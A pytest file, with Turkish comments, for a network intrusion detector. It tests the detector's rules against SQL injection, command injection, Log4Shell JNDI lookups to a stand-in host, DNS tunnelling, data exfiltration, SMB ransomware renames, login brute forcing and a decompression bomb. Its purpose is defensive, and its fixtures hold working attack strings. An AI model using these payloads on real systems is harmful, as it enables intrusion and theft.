# tests/test_audit3_rules.py
"""
Üçüncü bağımsız denetimde bulunan hatalar: ucuz atlatmalar, sıradan trafiği suçlayan kurallar ve
küçük bir dosyayla aracı kilitleyen girdiler.
"""
import gzip
import random
import string
import struct
import time
from urllib.parse import quote

import pytest

import config
from modules.app_layer.arp import ArpMessage
from modules.app_layer.http import read_http
from modules.app_layer.smb import SmbCommand, SmbMessage
from modules.models import PacketInfo, ThreatSeverity
from modules.parser import PCAPParser
from modules.rules.context import DetectionContext
from modules.rules.windows import RunningTotal
from modules.threat_detector import RULES, ThreatDetector

T0 = 1_700_000_000.0
CLIENT, SERVER, OUTSIDE = "192.168.1.10", "192.168.1.20", "93.184.216.34"
HIGH, MEDIUM, LOW, CRITICAL = (
    ThreatSeverity.HIGH, ThreatSeverity.MEDIUM, ThreatSeverity.LOW, ThreatSeverity.CRITICAL,
)
UNION = "1%27%20UNION%20SELECT%20a,b%20FROM%20users--%20-"
JNDI = b"${jndi:ldap://203.0.113.9:1389/a}"
RANDOM = random.Random(1)


def _packet(offset, src, sport, dst, dport, protocol="TCP", flags=None, **overrides) -> PacketInfo:
    fields = {
        "id": 1, "epoch_time": T0 + offset, "src_ip": src, "dst_ip": dst, "is_ipv6": False,
        "network_protocol": "IPv4", "transport_protocol": protocol, "application_protocol": None, "length": 100,
        "src_port": sport, "dst_port": dport, "tcp_flags": flags,
    }
    return PacketInfo(**(fields | overrides))


def _found(packets, rule_id) -> list[ThreatSeverity]:
    return [f.severity for f in ThreatDetector().detect(packets) if f.rule_id == rule_id]


def _web(payload: bytes) -> list[PacketInfo]:
    app = read_http(payload)
    return [_packet(0, OUTSIDE, 40000, SERVER, 80, flags="PA", application_protocol="HTTP", app=app)]


def _get(target="/", *headers: bytes) -> list[PacketInfo]:
    lines = b"".join(header + b"\r\n" for header in headers)
    return _web(b"GET " + target.encode() + b" HTTP/1.1\r\nHost: a.test\r\n" + lines + b"\r\n")


def _post(body: str, kind="application/x-www-form-urlencoded") -> list[PacketInfo]:
    return _web(f"POST /p HTTP/1.1\r\nContent-Type: {kind}\r\nContent-Length: {len(body)}\r\n\r\n{body}".encode())


# --- web: biçim, uzunluk ve sayı sınırının arkasına saklanma ---

@pytest.mark.parametrize("prefix", ["", "--=1&", "{=1&", '{:"x"&', "[=1&", "<=1&", "--=\r\n\r\n&"])
def test_first_character_of_the_body_does_not_hide_a_form_field(prefix):
    assert _found(_post(f"{prefix}id={UNION}"), "SEC-SQLI-001") == [MEDIUM]
    assert _found(_post(f"{prefix}ip=127.0.0.1;cat%20/etc/passwd"), "SEC-CMDI-001") == [MEDIUM]


def test_json_body_is_not_read_as_a_form():
    body = '{"url": "http://a.test/?x=1&note=it\'s 5\' or 1=1"}'
    values = _post(body, "application/json")
    context = DetectionContext(values)
    assert len([v for v in context.web_requests[0].values if v.location == "gövde"]) == 1


@pytest.mark.parametrize("header", [
    b"X-Api-Version: " + b"A" * 600 + JNDI,
    b"User-Agent: " + b"A" * 600 + JNDI,
    b"User-Agent: " + b"A" * 500 + JNDI,
    b"Content-Type: " + b"a" * 200 + JNDI,
    b"Authorization: Bearer " + JNDI,
    b"Content-Disposition: " + JNDI,
    b"Content-Encoding: " + JNDI,
    b"X-A: ${" + b"${lower:" * 12 + b"j" + b"}" * 12 + b"ndi:ldap://203.0.113.9/a}",
    b"X-A: ${" + b"${lower:" * 100 + b"j" + b"}" * 100 + b"ndi:ldap://203.0.113.9/a}",
], ids=["dolgu", "ajan", "sınır", "tür", "yetki", "ek", "kodlama", "12kat", "100kat"])
def test_jndi_is_found_wherever_the_header_puts_it(header):
    assert _found(_get("/", header), "SEC-LOG4SHELL-001") == [MEDIUM]


def test_decoy_headers_do_not_push_the_attack_out():
    decoys = [b"X-%d: ${a}" % i for i in range(20)]
    assert _found(_get("/", *decoys, b"X-Real: " + JNDI), "SEC-LOG4SHELL-001") == [MEDIUM]
    flood = [b"X-%d: ${a}" % i for i in range(200)]
    assert _get("/", *flood)[0].app.body_cut, "Bakılmayan başlık rapora yazılmıyor"


def test_padding_in_the_address_does_not_hide_the_attack():
    assert _found(_get(f"/?z={'A' * 2100}&id={UNION}"), "SEC-SQLI-001") == [MEDIUM]
    assert not _get(f"/?z={'A' * 2100}")[0].app.body_cut
    assert _get(f"/?z={'A' * 9000}")[0].app.body_cut


def test_long_header_shows_the_attack_not_the_secret_before_it():
    secret = "S3cretSession" * 60
    message = _get("/", f"X-Data: {secret}' UNION SELECT 1".encode())[0].app
    (_name, value), = message.suspect_headers
    assert "UNION SELECT" in value
    assert "S3cret" not in value


# --- SQL ve komut ekleme ---

@pytest.mark.parametrize("value", [
    "admin'#", "' OR TRUE-- -", "' OR 1-- -", "' OR 'a'<>'b", "' OR 1 LIKE 1#", "' OR NOT 1=2-- -", "1 OR 1 IN (1)",
    "' AND (SELECT 1 FROM users LIMIT 1)=1-- -", "' OR EXISTS(SELECT 1)-- -",
    "1 AND ASCII(SUBSTR((SELECT x FROM users LIMIT 1),1,1))>64", "1 AND 1=CONVERT(int,(SELECT @@version))",
    "1 UNION VALUES(1,2)", "1' UNION TABLE users-- -", "' || (SELECT x FROM users) || '",
    "1 INTO OUTFILE '/var/www/a.php'", "1'UNION(SELECT(a),b FROM users)-- -",
    "select a from b' UNION SELECT a,b FROM users-- -", "select a from b ' UNION SELECT a,b FROM users WHERE 'a'='a",
])
def test_sql_injection_variants(value):
    assert _found(_get(f"/?id={quote(value, safe='')}"), "SEC-SQLI-001") == [MEDIUM]


@pytest.mark.parametrize("value", [
    "select a from b where x='it''s' and y=\"O'Brien\" union select 1,2", "select a from b -- don't\nwhere c=1",
    "O'Brien and 5 friends", "rock 'n' roll or 1 hour", "C#", "size 5 and (select one)", "union values matter",
    "fields 'a' and 'b'", "5' or 6' tall", "convert(select)", "Ali'nin #1 kitabı",
])
def test_ordinary_values_are_not_sql_injection(value):
    assert _found(_get(f"/?q={quote(value, safe='')}"), "SEC-SQLI-001") == []


@pytest.mark.parametrize("value", [
    "127.0.0.1\nid", "127.0.0.1;nslookup x.evil.com", "127.0.0.1;c''at /etc/passwd", "127.0.0.1;w'h'oami",
    "127.0.0.1;{cat,/etc/passwd}",
])
def test_command_injection_variants(value):
    assert _found(_get(f"/?ip={quote(value, safe='')}"), "SEC-CMDI-001") == [MEDIUM]


@pytest.mark.parametrize("value", ["fields=name;id", "it''s; don't", "a;{b,c}", "x; nslookup nedir", "1\nidea"])
def test_ordinary_values_are_not_commands(value):
    assert _found(_get(f"/?q={quote(value, safe='')}"), "SEC-CMDI-001") == []


# --- DNS tüneli ---

def _queries(names, kind="A", step=1.4) -> list[PacketInfo]:
    return [
        _packet(i * step, CLIENT, 40000 + i, "9.9.9.9", 53, "UDP", application_protocol="DNS", dns_query_name=name,
                dns_query_type=kind)
        for i, name in enumerate(names)
    ]


def _noise(length: int) -> str:
    return "".join(RANDOM.choice(string.ascii_lowercase + "234567") for _ in range(length))


WORDS = [
    "green", "blue", "river", "stone", "happy", "maria", "daily", "kitchen", "travel", "garden", "photo", "studio",
    "books", "music", "coffee", "little", "recipes", "school", "market", "design", "family", "sports", "science",
]


def test_tenant_names_and_blocklist_lookups_are_not_a_critical_tunnel():
    tenants = ["www." + "".join(RANDOM.sample(WORDS, 3)) + ".zendesk.com" for _ in range(40)]
    lookups = [f"{i}.{i + 1}.113.203.origin.asn.cymru.com" for i in range(40)]
    assert set(_found(_queries(tenants), "SEC-DNS-TUNNEL-001")) <= {LOW}
    assert _found(_queries(lookups, "TXT"), "SEC-DNS-TUNNEL-001") == [LOW]


def test_encoded_names_are_still_critical():
    encoded = [f"{_noise(40)}.evil.com" for _ in range(40)]
    assert _found(_queries(encoded), "SEC-DNS-TUNNEL-001") == [CRITICAL]
    # Sözcük gibi görünen adlar araya karıştırılınca tünel hafiflemez.
    mixed = encoded + ["".join(RANDOM.sample(WORDS, 3)) + ".evil.com" for _ in range(40)]
    assert CRITICAL in _found(_queries(mixed, step=0.5), "SEC-DNS-TUNNEL-001")
    # Kısa etiketli sorgular da karışsa: Cobalt Strike'ın gerçek tüneli böyledir.
    split = [".".join(_noise(11) for _ in range(5)) + ".evil.com" for _ in range(200)]
    blended = [name for pair in zip(split, encoded * 5, strict=True) for name in pair]
    assert CRITICAL in _found(_queries(blended, step=0.2), "SEC-DNS-TUNNEL-001")
    # Sekizli gibi duran ama veri de taşıyan TXT adı kara liste sorgusu değildir.
    dressed = [f"1.2.3.4.{_noise(9)}.evil.com" for _ in range(40)]
    assert _found(_queries(dressed, "TXT"), "SEC-DNS-TUNNEL-001") == [CRITICAL]


def test_data_split_into_short_labels_is_reported_low():
    names = [".".join(_noise(11) for _ in range(5)) + ".evil.com" for _ in range(80)]
    assert _found(_queries(names, step=0.3), "SEC-DNS-TUNNEL-001") == [LOW]


# --- veri sızdırma ---

def _stream(out_bytes, in_bytes, seconds, protocol="UDP") -> list[PacketInfo]:
    count = 400
    packets = []
    for i in range(count):
        at = i * seconds / count
        packets.append(_packet(at, CLIENT, 50000, OUTSIDE, 3478, protocol, length=out_bytes // count))
        packets.append(_packet(at + 0.001, OUTSIDE, 3478, CLIENT, 50000, protocol, length=max(60, in_bytes // count)))
    return packets


MB = 1024 * 1024


@pytest.mark.parametrize("out_bytes, in_bytes, seconds, protocol, expected", [
    (65 * MB, 31 * MB, 280, "UDP", LOW),
    (65 * MB, 1 * MB, 280, "UDP", CRITICAL),
    (65 * MB, 31 * MB, 20, "UDP", CRITICAL),
    (65 * MB, 31 * MB, 280, "TCP", CRITICAL),
], ids=["görüşme", "tek yönlü", "hızlı", "tcp"])
def test_only_a_two_way_call_is_lowered(out_bytes, in_bytes, seconds, protocol, expected):
    assert _found(_stream(out_bytes, in_bytes, seconds, protocol), "SEC-EXFIL-001") == [expected]


# --- fidye yazılımı ---

def _rename(i, path, offset) -> PacketInfo:
    command = SmbCommand(2, "RENAME", False, 0, False, i, 5, path=path)
    return _packet(offset, CLIENT, 50000, SERVER, 445, flags="PA", app=SmbMessage((command,)))


def _overwrite(i, path, offset) -> PacketInfo:
    command = SmbCommand(2, "CREATE", False, 0, False, 9000 + i, 5, path=path, writes=True, disposition=1)
    return _packet(offset, CLIENT, 50000, SERVER, 445, flags="PA", app=SmbMessage((command,)))


def test_ransomware_without_a_common_added_extension():
    scattered = [_rename(i, f"d/belge{i}.docx.{_noise(5)}", i * 0.7) for i in range(60)]
    assert _found(scattered, "SEC-RANSOMWARE-SMB-001") == [MEDIUM]
    renames = [_rename(i, f"d/{_noise(10)}.kilit", i * 0.7) for i in range(60)]
    writes = [_overwrite(i, f"d/belge{i}.docx", i * 0.7) for i in range(60)]
    assert _found(renames + writes, "SEC-RANSOMWARE-SMB-001") == [MEDIUM]
    assert _found(renames, "SEC-RANSOMWARE-SMB-001") == [], "Belgelere dokunmayan yeniden adlandırma olağandır"


def test_numbered_backups_are_not_ransomware():
    backups = [_rename(i, f"yedek/db.sql.{i}", i * 0.7) for i in range(60)]
    assert _found(backups, "SEC-RANSOMWARE-SMB-001") == []


# --- servisler ve web girişi ---

@pytest.mark.parametrize("length, expected", [(400, [MEDIUM]), (100, [])])
def test_remote_access_client_without_push_flag(length, expected):
    there, back = (OUTSIDE, 50000, SERVER, 3389), (SERVER, 3389, OUTSIDE, 50000)
    packets = [
        _packet(0, *there, flags="S"), _packet(0.1, *back, flags="SA"), _packet(0.2, *there, flags="A"),
        _packet(0.3, *there, flags="A", length=length), _packet(0.4, *back, flags="PA", length=300),
    ]
    assert _found(packets, "SEC-EXPOSED-REMOTE-001") == expected


@pytest.mark.parametrize("target", ["/login/{}", "/{}"], ids=["sonek", "büyük harf"])
def test_changing_the_login_address_does_not_hide_the_attack(target):
    def path(i):
        return target.format(i) if target != "/{}" else "/" + ("login" if i % 2 else "LoGin")

    packets = []
    for i in range(config.WEB_LOGIN_ATTEMPT_THRESHOLD * 2):
        payload = f"POST {path(i)} HTTP/1.1\r\nContent-Length: 12\r\n\r\npassword=abc".encode()
        packets.append(_packet(i * 0.5, OUTSIDE, 40000 + i, SERVER, 80, flags="PA", app=read_http(payload)))
    assert _found(packets, "SEC-WEB-LOGIN-001") == [MEDIUM]


def test_wordpress_xmlrpc_password_guessing():
    def packets(method):
        body = f"<methodCall><methodName>{method}</methodName><params><param><value>a</value></param></params>"
        payload = f"POST /xmlrpc.php HTTP/1.1\r\nContent-Length: {len(body)}\r\n\r\n{body}".encode()
        return [
            _packet(i * 0.5, OUTSIDE, 40000 + i, SERVER, 80, flags="PA", app=read_http(payload))
            for i in range(config.WEB_LOGIN_ATTEMPT_THRESHOLD * 2)
        ]

    assert _found(packets("wp.getUsersBlogs"), "SEC-WEB-LOGIN-001") == [MEDIUM]
    assert _found(packets("wp.getPosts"), "SEC-WEB-LOGIN-001") == []


# --- küçük dosyayla aracı kilitleme ---

def _many_arp(count):
    return [
        _packet(0, None, None, None, None, "ARP", app=ArpMessage(
            True, "02:00:00:00:00:66", f"10.{i >> 16}.{i >> 8 & 255}.{i & 255}", "02:00:00:00:00:02", "10.0.0.1", False,
        ))
        for i in range(count)
    ]


def _many_dns_answers(count):
    fields = {"application_protocol": "DNS", "dns_query_name": "a.com", "dns_query_type": "A", "dns_transaction_id": 7}
    answers = [
        _packet(1, "9.9.9.9", 53, CLIENT, 5555, "UDP", **fields, dns_is_response=True, dns_rcode=0,
                dns_answers=(("1.1.1.1", "a.com"), (f"20.{i >> 16}.{i >> 8 & 255}.{i & 255}", "a.com")))
        for i in range(count)
    ]
    return [_packet(0, CLIENT, 5555, "9.9.9.9", 53, "UDP", **fields), *answers]


def _many_callbacks(count):
    app = read_http(b"GET /" + JNDI + b" HTTP/1.1\r\n\r\n")
    attempts = [
        _packet(i * 1e-4, f"21.{i >> 16}.{i >> 8 & 255}.{i & 255}", 4000, SERVER, 80, flags="PA", app=app)
        for i in range(count)
    ]
    return attempts + [
        _packet(20 + i * 1e-4, SERVER, 1024 + i % 60000, "203.0.113.9", 1389, flags="S") for i in range(count)
    ]


def _many_probes(count):
    app = read_http(b"GET /.env HTTP/1.1\r\n\r\n")
    return [
        _packet(i * 1e-3, f"10.0.{i >> 8}.{i & 255}", 4000 + j, f"20.1.1.{j + 1}", 80, flags="PA", app=app)
        for i in range(count // 3) for j in range(3)
    ]


def _many_fragments(count):
    replies = [
        _packet(window * 11, f"20.1.1.{server + 1}", 53, SERVER, 5555, "UDP", length=60)
        for window in range(count // 20) for server in range(10)
    ]
    return replies + [
        _packet(i * 1e-3, f"20.1.1.{i % 10 + 1}", None, SERVER, None, "UDP", length=60) for i in range(count)
    ]


@pytest.mark.parametrize("build, count", [
    (_many_arp, 30_000), (_many_dns_answers, 12_000), (_many_callbacks, 8_000), (_many_probes, 30_000),
    (_many_fragments, 40_000),
], ids=["arp", "dns", "log4shell", "yol", "yansıtma"])
def test_rules_stay_fast_on_hostile_input(build, count):
    """Bu girdiler 1-10 MB'tır ve düzeltmeden önce onlarca saniye ile dakikalar sürüyordu."""
    context = DetectionContext(build(count))
    started = time.process_time()
    for rule in RULES:
        rule(context)
    assert time.process_time() - started < 10


def test_running_total_matches_a_plain_sum():
    parts = [(RANDOM.randrange(50) / 2, RANDOM.randrange(1500)) for _ in range(300)]
    total = RunningTotal(list(parts))
    for _ in range(200):
        start, end = sorted(RANDOM.randrange(52) / 2 for _ in range(2))
        assert total.between(start, end) == sum(size for at, size in parts if start <= at <= end)


def _capture(path, packets, compress=True):
    head = struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1)
    with (gzip.open if compress else open)(path, "wb") as file:
        file.write(head)
        for _ in range(packets):
            file.write(struct.pack("<IIII", 1_700_000_000, 0, 60_000, 60_000) + bytes(60_000))


def test_compressed_bomb_stops_with_a_note(tmp_path, monkeypatch):
    monkeypatch.setattr("modules.capture_stream._FREELY_EXPANDED_BYTES", 1_000_000)
    bomb = tmp_path / "bomba.pcap"
    _capture(bomb, 400)
    parser = PCAPParser(bomb)
    assert 0 < len(parser.parse()) < 400
    assert [note for note in parser.capture_notes if "100 katından fazlasına" in note]
    assert not [note for note in parser.capture_notes if "kesik ya da bozuk" in note]


def test_ordinary_compression_is_read_whole(tmp_path):
    capture = tmp_path / "kayit.pcap"
    _capture(capture, 400)
    parser = PCAPParser(capture)
    assert len(parser.parse()) == 400
    assert not [note for note in parser.capture_notes if "katından" in note]


def test_empty_capture_says_so(tmp_path):
    empty = tmp_path / "bos.pcap"
    _capture(empty, 0, compress=False)
    parser = PCAPParser(empty)
    assert parser.parse() == []
    assert parser.capture_notes == ["Kayıtta hiç paket yok; incelenecek trafik bulunamadı."]
